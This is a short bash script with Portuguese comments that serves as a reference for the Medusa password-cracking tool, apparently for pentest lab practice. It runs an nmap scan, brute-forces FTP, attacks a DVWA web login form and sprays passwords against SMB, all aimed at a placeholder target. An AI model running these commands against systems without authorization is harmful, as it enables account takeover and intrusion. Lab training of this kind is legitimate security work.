#!/usr/bin/env bash
# Referência de comandos Medusa (apenas para ambientes autorizados)

TARGET="<IP_DO_ALVO>"

# 1. Reconhecimento inicial
nmap -sS -sV -p 21,80,139,445 "$TARGET"

# 2. Força bruta em FTP
medusa -h "$TARGET" -U wordlist-exemplo.txt -P wordlist-exemplo.txt -M ftp -t 4 -f

# 3. Formulário Web (exemplo DVWA em nível Low)
medusa -h "$TARGET" -u admin -P wordlist-exemplo.txt -M web-form \
  -m DIR:/dvwa \
  -m FORM:/dvwa/login.php \
  -m DENY-SIGNAL:"Login failed" \
  -m COOKIE:"PHPSESSID=<COOKIE>; security=low" \
  -t 2

# 4. Password spraying em SMB
medusa -h "$TARGET" -U wordlist-exemplo.txt -p "123456" -M smbnt -t 2